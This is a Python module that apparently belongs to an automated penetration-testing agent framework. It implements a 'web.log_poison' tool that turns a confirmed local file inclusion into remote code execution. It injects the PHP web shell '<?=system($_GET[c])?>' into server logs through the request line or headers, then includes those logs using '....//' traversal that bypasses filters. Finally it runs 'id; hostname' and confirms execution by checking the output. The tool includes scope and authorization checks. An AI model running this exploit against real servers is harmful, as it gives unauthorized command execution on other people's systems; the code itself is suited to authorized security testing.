"""Generic log-poisoning helper for an already-confirmed LFI include.

The caller supplies the exact LFI request template (usually produced by
``http.lfi_probe``), candidate log paths and a quote-free PHP payload.  The
tool writes the payload into a request line or header, includes the log through
the LFI primitive, and verifies command execution with a caller-supplied
marker.  It is deliberately independent of any target-specific endpoint.
"""
from __future__ import annotations

import hashlib
import http.client
import json
import secrets
import ssl
import time
from typing import Any
from urllib.parse import parse_qsl, quote, urlencode, urlsplit

from ..contracts import (
    ObservationSource,
    RetryPolicy,
    RiskLevel,
    ScopeCheck,
    SideEffectClass,
    ToolResult,
    ToolResultStatus,
    ToolSpec,
)
from ..redaction import redact_url
from ..timeutil import utc_now
from .base import BaseTool, ToolContext

_DEFAULT_LOG_PATHS = [
    "/var/log/nginx/error.log",
    "/var/log/nginx/access.log",
    "/var/log/apache2/error.log",
    "/var/log/apache2/access.log",
    "/var/log/httpd/error_log",
    "/var/log/php-fpm/error.log",
]
_DEFAULT_PAYLOAD = "<?=system($_GET[c])?>"
_DEFAULT_MARKERS = ["uid=", "gid="]


def _lfi_value(log_path: str, encoding: str, depth: int) -> str:
    path = log_path.lstrip("/")
    if encoding == "absolute":
        return "/" + path
    if encoding == "plain":
        return path
    # ``....//`` survives a naive single-pass str_replace('../', '').
    return ("....//" * max(1, int(depth))) + path


def _raw_response(status: int, reason: str, version: int,
                  headers: list[tuple[str, str]], body: bytes) -> bytes:
    head = f"HTTP/{1.1 if version == 11 else 1.0} {status} {reason}\r\n"
    for name, value in headers:
        head += f"{name}: {value}\r\n"
    head += "\r\n"
    return head.encode("iso-8859-1", errors="replace") + body


class LogPoisonTool(BaseTool):
    def __init__(self) -> None:
        super().__init__(
            ToolSpec(
                tool_id="web.log_poison",
                planning={
                    "purpose": "rce-verification",
                    "consumes": ["primitive"],
                    "produces": "primitive",
                    "estimated_calls": 1,
                },
                version="1",
                description=(
                    "在已确认的 LFI include 原语上尝试通用日志投毒：把无引号 PHP "
                    "payload 写入日志请求行/UA，再 include 日志并带命令参数，"
                    "用 uid=/gid= 等 marker 确认 RCE。仅在显式启用时可用。"
                ),
                input_schema={
                    "type": "object",
                    "additionalProperties": False,
                    "properties": {
                        "lfi_url_template": {
                            "type": "string",
                            "minLength": 1,
                            "pattern": "^https?://",
                            "description": "必须包含 {payload} 占位符；通常来自 http.lfi_probe 的 exact request",
                        },
                        "lfi_method": {"type": "string", "enum": ["GET", "POST"]},
                        "lfi_param": {"type": "string", "minLength": 1},
                        "lfi_param_location": {
                            "type": "string",
                            "enum": ["query", "body"],
                        },
                        "lfi_encoding": {
                            "type": "string",
                            "enum": ["nest_dot", "plain", "absolute"],
                        },
                        "lfi_depth": {"type": "integer", "minimum": 1, "maximum": 12},
                        "log_paths": {
                            "type": "array",
                            "minItems": 1,
                            "items": {"type": "string", "minLength": 1},
                        },
                        "payload_template": {
                            "type": "string",
                            "minLength": 1,
                            "maxLength": 512,
                        },
                        "trigger_param": {"type": "string", "minLength": 1},
                        "verify_command": {"type": "string", "minLength": 1},
                        "expected_markers": {
                            "type": "array",
                            "items": {"type": "string", "minLength": 1},
                        },
                        "poison_via": {
                            "type": "string",
                            "enum": ["request_line", "user_agent", "header"],
                        },
                        "use_null_byte": {"type": "boolean"},
                        "allow_quotes": {"type": "boolean"},
                        "max_attempts": {
                            "type": "integer",
                            "minimum": 1,
                            "maximum": 20,
                        },
                        "timeout_seconds": {
                            "type": "number",
                            "minimum": 0.1,
                            "maximum": 120,
                        },
                        "verify_tls": {"type": "boolean"},
                    },
                    "required": [
                        "lfi_url_template",
                        "lfi_method",
                        "lfi_param",
                        "lfi_param_location",
                    ],
                },
                output_schema={
                    "type": "object",
                    "properties": {
                        "preview": {"type": "string"},
                        "artifact_refs": {"type": "array"},
                        "primitive": {"type": ["object", "null"]},
                        "results": {"type": "array"},
                    },
                    "required": ["preview", "artifact_refs", "results"],
                },
                risk_level=RiskLevel.HIGH,
                scope_tags=["authorized_target"],
                scope_check=ScopeCheck.HTTP_URL,
                evidence_class=ObservationSource.TARGET_DIRECT,
                default_timeout_seconds=60,
                max_output_bytes=1_048_576,
                max_preview_bytes=16384,
                side_effect_class=SideEffectClass.POTENTIAL,
                retry_policy=RetryPolicy(
                    retryable=False, max_retries=0, idempotency_required=True
                ),
                requires_authorization=True,
                sandbox_profile="network-scoped",
                contract_test_ref="tests/contracts/test_log_poison.py",
            )
        )

    @staticmethod
    def _connection(scheme: str, host: str, port: int, timeout: float,
                    verify_tls: bool) -> http.client.HTTPConnection:
        if scheme == "https":
            context = ssl.create_default_context()
            if not verify_tls:
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
            return http.client.HTTPSConnection(
                host, port, timeout=timeout, context=context
            )
        return http.client.HTTPConnection(host, port, timeout=timeout)

    @staticmethod
    def _send(
        *,
        scheme: str,
        host: str,
        port: int,
        method: str,
        path: str,
        headers: dict[str, str],
        body: bytes | None,
        timeout: float,
        verify_tls: bool,
    ) -> tuple[int, list[tuple[str, str]], bytes, bytes]:
        conn = LogPoisonTool._connection(scheme, host, port, timeout, verify_tls)
        try:
            conn.putrequest(method, path, skip_host=True, skip_accept_encoding=True)
            for name, value in headers.items():
                conn.putheader(name, value)
            if body is not None:
                conn.putheader("Content-Length", str(len(body)))
            conn.endheaders(body)
            response = conn.getresponse()
            response_body = response.read()
            response_headers = response.getheaders()
            raw = _raw_response(
                response.status,
                response.reason,
                response.version,
                response_headers,
                response_body,
            )
            return response.status, response_headers, response_body, raw
        finally:
            conn.close()

    def execute(self, args: dict[str, Any], ctx: ToolContext) -> ToolResult:
        started = utc_now()
        action_id = str(ctx.options.get("action_id", ""))
        if not ctx.options.get("enable_web_rce"):
            return self._error(
                action_id,
                code="disabled",
                message="web.log_poison is disabled; set enable_web_rce=true",
                started_at=started,
            )
        template = str(args["lfi_url_template"]).strip()
        if "{payload}" not in template:
            return self._error(
                action_id,
                code="invalid_arguments",
                message="lfi_url_template must contain a {payload} placeholder",
                started_at=started,
            )
        lfi_method = str(args["lfi_method"]).upper()
        lfi_param = str(args["lfi_param"])
        location = str(args["lfi_param_location"])
        encoding = str(args.get("lfi_encoding") or "nest_dot")
        depth = int(args.get("lfi_depth") or 8)
        log_paths = [
            str(item) for item in args.get("log_paths") or _DEFAULT_LOG_PATHS
        ]
        payload_template = str(args.get("payload_template") or _DEFAULT_PAYLOAD)
        trigger_param = str(args.get("trigger_param") or "c")
        verify_command = str(args.get("verify_command") or "id; hostname")
        expected_markers = [
            str(item) for item in args.get("expected_markers") or _DEFAULT_MARKERS
        ]
        poison_via = str(args.get("poison_via") or "request_line")
        use_null_byte = bool(args.get("use_null_byte", True))
        allow_quotes = bool(args.get("allow_quotes", False))
        max_attempts = int(args.get("max_attempts") or 8)
        timeout = float(args.get("timeout_seconds") or self.spec().default_timeout_seconds)
        remaining = ctx.remaining_seconds()
        if remaining is not None:
            timeout = max(0.1, min(timeout, remaining))
        verify_tls = bool(args.get("verify_tls", True))
        if not ctx.scope.allow_insecure_tls and verify_tls is False:
            return self._error(
                action_id,
                code="insecure_tls_not_authorized",
                message="verify_tls=false is not authorized by the scope",
                started_at=started,
            )
        if not allow_quotes and ('"' in payload_template or "\n" in payload_template
                                 or "\r" in payload_template):
            return self._error(
                action_id,
                code="invalid_payload",
                message="payload must not contain double quotes or CR/LF",
                started_at=started,
            )

        # Scope-check the include URL with a benign placeholder before any
        # raw socket request.
        benign = template.replace("{payload}", "x")
        allowed, reason = ctx.scope_checker.check_url(benign, ctx.scope)
        if not allowed:
            return self._error(
                action_id, code="scope_rejected", message=reason, started_at=started
            )
        parsed = urlsplit(benign)
        scheme = (parsed.scheme or "").lower()
        host = parsed.hostname or ""
        port = parsed.port or (443 if scheme == "https" else 80)
        if not host:
            return self._error(
                action_id,
                code="invalid_arguments",
                message="lfi_url_template has no host",
                started_at=started,
            )

        results: list[dict[str, Any]] = []
        artifact_refs: list[Any] = []
        primitive: dict[str, Any] | None = None
        send_errors = 0
        for log_path in log_paths[:max_attempts]:
            if ctx.should_cancel():
                break
            lfi_value = _lfi_value(log_path, encoding, depth)
            include_url = template.replace("{payload}", quote(lfi_value, safe=""))
            if location == "query":
                separator = "&" if "?" in include_url else "?"
                include_url = (
                    include_url
                    + separator
                    + urlencode({trigger_param: verify_command})
                )
                include_path = urlsplit(include_url).path or "/"
                if urlsplit(include_url).query:
                    include_path += "?" + urlsplit(include_url).query
                include_body = None
            else:
                include_path = urlsplit(include_url).path or "/"
                if urlsplit(include_url).query:
                    include_path += "?" + urlsplit(include_url).query
                include_body = urlencode(
                    {
                        lfi_param: lfi_value,
                        trigger_param: verify_command,
                    }
                ).encode("utf-8")

            poison_path = "/poison-" + secrets.token_hex(6)
            poison_headers = {
                "Host": host if port in {80, 443} else f"{host}:{port}",
                "Connection": "close",
                "User-Agent": "Mozilla/5.0",
            }
            if poison_via == "request_line":
                poison_path = "/" + payload_template + ("%00" if use_null_byte else "")
            elif poison_via == "user_agent":
                poison_headers["User-Agent"] = payload_template
            else:
                poison_headers["X-Poison"] = payload_template

            try:
                poison_status, _, poison_body, poison_raw = self._send(
                    scheme=scheme,
                    host=host,
                    port=port,
                    method="GET",
                    path=poison_path,
                    headers=poison_headers,
                    body=None,
                    timeout=timeout,
                    verify_tls=verify_tls,
                )
            except (OSError, http.client.HTTPException, ValueError) as exc:
                send_errors += 1
                results.append(
                    {
                        "log_path": log_path,
                        "error": redact_url(str(exc))[:300],
                        "stage": "poison",
                    }
                )
                continue

            poison_ref = self._write_artifact(
                ctx,
                poison_raw,
                media_type="application/octet-stream",
                observation_source=ObservationSource.TARGET_DIRECT,
                source_action_id=action_id or None,
                max_output_bytes=self.spec().max_output_bytes,
            )
            artifact_refs.append(poison_ref)
            time.sleep(0.05)

            include_headers = {
                "Host": host if port in {80, 443} else f"{host}:{port}",
                "Connection": "close",
                "User-Agent": "Mozilla/5.0",
            }
            if include_body is not None:
                include_headers["Content-Type"] = "application/x-www-form-urlencoded"
            try:
                include_status, _, include_body_bytes, include_raw = self._send(
                    scheme=scheme,
                    host=host,
                    port=port,
                    method="POST" if include_body is not None else lfi_method,
                    path=include_path,
                    headers=include_headers,
                    body=include_body,
                    timeout=timeout,
                    verify_tls=verify_tls,
                )
            except (OSError, http.client.HTTPException, ValueError) as exc:
                send_errors += 1
                results.append(
                    {
                        "log_path": log_path,
                        "error": redact_url(str(exc))[:300],
                        "stage": "include",
                    }
                )
                continue

            include_ref = self._write_artifact(
                ctx,
                include_raw,
                media_type="application/octet-stream",
                observation_source=ObservationSource.TARGET_DIRECT,
                source_action_id=action_id or None,
                max_output_bytes=self.spec().max_output_bytes,
            )
            artifact_refs.append(include_ref)
            text = include_body_bytes.decode("utf-8", errors="replace")
            markers_hit = [marker for marker in expected_markers if marker in text]
            parse_error = "PHP Parse error" in text or "unexpected" in text.lower()
            classification = "inconclusive"
            if markers_hit:
                classification = "rce_confirmed"
            elif parse_error:
                classification = "parse_error"
            elif "语言包" in text or "language pack" in text.lower():
                classification = "include_rejected"
            elif include_body_bytes and include_ref.raw_complete:
                classification = "no_marker"
            item = {
                "log_path": log_path,
                "poison_via": poison_via,
                "poison_status": poison_status,
                "poison_body_sha256": hashlib.sha256(poison_body).hexdigest(),
                "poison_artifact_id": poison_ref.artifact_id,
                "include_url": redact_url(include_url),
                "include_status": include_status,
                "include_body_sha256": hashlib.sha256(include_body_bytes).hexdigest(),
                "include_artifact_id": include_ref.artifact_id,
                "markers": markers_hit,
                "classification": classification,
                "raw_complete": poison_ref.raw_complete and include_ref.raw_complete,
            }
            results.append(item)
            if (
                classification == "rce_confirmed"
                and primitive is None
                and poison_ref.raw_complete
                and include_ref.raw_complete
            ):
                primitive = {
                    "primitive_type": "rce",
                    "transport": "log_poison",
                    "log_path": log_path,
                    "payload": payload_template,
                    "trigger_param": trigger_param,
                    "command": verify_command,
                    "markers": markers_hit,
                    "artifact_id": include_ref.artifact_id,
                    "poison_artifact_id": poison_ref.artifact_id,
                    "exact_request": {
                        "method": "POST" if include_body is not None else lfi_method,
                        "url": include_url,
                        "headers": include_headers,
                        "body": (
                            include_body.decode("utf-8") if include_body else None
                        ),
                    },
                    "poison_request": {
                        "method": "GET",
                        "path": poison_path,
                        "headers": poison_headers,
                    },
                }

        if send_errors and not results:
            return self._error(
                action_id,
                code="log_poison_error",
                message="all poison/include requests failed",
                started_at=started,
            )
        payload = {
            "template": redact_url(template),
            "log_paths": log_paths,
            "results": results,
            "primitive": primitive,
            "requests_sent": len(results),
            "cancelled": ctx.should_cancel(),
        }
        preview_bytes = json.dumps(payload, ensure_ascii=False).encode("utf-8")
        raw_complete = bool(artifact_refs) and all(
            getattr(ref, "raw_complete", False) for ref in artifact_refs
        )
        return ToolResult(
            action_id=action_id,
            tool_id=self.spec().tool_id,
            tool_version=self.spec().version,
            status=ToolResultStatus.OK,
            started_at=started,
            finished_at=utc_now(),
            duration_ms=int((utc_now() - started).total_seconds() * 1000),
            preview=preview_bytes.decode("utf-8")[: self.spec().max_preview_bytes],
            artifact_refs=artifact_refs,
            metadata=payload,
            raw_complete=raw_complete,
        )
